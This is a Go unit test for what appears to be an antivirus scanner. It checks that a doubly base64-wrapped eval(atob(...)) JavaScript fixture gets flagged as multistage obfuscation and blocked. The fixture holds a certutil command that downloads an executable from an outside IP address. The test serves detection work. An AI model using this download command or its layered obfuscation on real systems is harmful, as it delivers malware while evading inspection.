package av

import (
	"encoding/base64"
	"testing"
)

func TestV3MultistageScript(t *testing.T) {
	payload := "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"
	stage1 := "eval(atob('" + base64.StdEncoding.EncodeToString([]byte(payload)) + "'))"
	outer := "eval(atob('" + base64.StdEncoding.EncodeToString([]byte(stage1)) + "'))"
	r := avScanBytes(t, "double.js", []byte(outer), nil)
	if !hasFinding(r, "SCRIPT_OBFUSCATED_STAGE", "double.js", "decoded stage") || !hasFinding(r, "SCRIPT_MULTISTAGE_OBFUSCATION", "double.js", "decoded obfuscation stages") || r.State != "blocked" {
		t.Fatalf("multistage findings missing: state=%s findings=%+v", r.State, r.Findings)
	}
	if r.Files[0].Analysis == nil || r.Files[0].Analysis.Scripts == nil || r.Files[0].Analysis.Scripts.Stages < 2 {
		t.Fatalf("multistage analysis missing: %+v", r.Files[0].Analysis)
	}
}
